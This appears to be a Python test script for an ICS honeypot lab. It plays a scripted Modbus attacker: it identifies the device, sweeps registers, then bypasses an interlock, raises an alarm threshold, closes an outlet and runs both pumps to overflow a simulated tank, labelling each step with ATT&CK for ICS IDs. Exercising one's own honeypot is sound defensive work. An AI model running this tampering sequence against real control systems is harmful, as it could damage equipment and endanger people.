#!/usr/bin/env python3
"""Scripted adversary scenario for exercising YOUR OWN honeypot in a lab.

It walks through recon -> collection -> manipulation so you can watch the
simulated process react and see the ATT&CK for ICS tags appear in the log.
Never point this at equipment you do not own.
"""

import argparse
import time

from ics_honeypot.client import Client, ModbusError


def show(c: Client, label: str) -> None:
    ir = c.read_input(0, 9)
    di = c.read_bits(2, 0, 8)
    print(
        f"[{label:>10}] level={ir[0]:5d} mm  in={ir[1] / 10:5.1f} L/s  out={ir[2] / 10:5.1f} L/s  "
        f"P1={ir[5] / 10:5.1f}%  P2={ir[6] / 10:5.1f}%  HH={int(di[4])} overflow={int(di[5])}"
    )


def main() -> None:
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default="127.0.0.1")
    ap.add_argument("--port", type=int, default=5020)
    ap.add_argument("--wait", type=float, default=420, help="max seconds to watch the process after tampering")
    a = ap.parse_args()

    for _ in range(30):
        try:
            c = Client(a.host, a.port)
            break
        except OSError:
            time.sleep(1)
    else:
        raise SystemExit("honeypot not reachable")

    with c:
        print("== Discovery: device identification (T0888)")
        print("  ", c.device_id())
        print("== Collection: sweep holding registers (T0861)")
        for start in range(0, 64, 8):
            try:
                print(f"   HR{start:03d}: {c.read_holding(start, 8)}")
            except ModbusError as e:
                print(f"   HR{start:03d}: exception {e.code}")
        print("== Collection: monitor process state (T0801)")
        for _ in range(10):
            show(c, "baseline")
            time.sleep(1)
        print("== Impair: manual mode, bypass interlock, raise HH, close outlet, start both pumps")
        c.write_coil(2, False)  # T0858 Change Operating Mode
        c.write_coil(3, False)  # T0878 Alarm Suppression (interlock bypass)
        c.write_register(4, 5500)  # T0838 Modify Alarm Settings
        c.write_register(5, 0)  # T0836 Modify Parameter
        c.write_coil(0, True)  # T1692.001 Unauthorized Message: Command Message
        c.write_coil(1, True)
        end = time.time() + a.wait
        while time.time() < end:
            show(c, "tampered")
            if c.read_bits(2, 5, 1)[0]:
                print("== Impact: tank overflowing (T0831 / T0880 / T0879 raised by the honeypot)")
                break
            time.sleep(2)


if __name__ == "__main__":
    main()
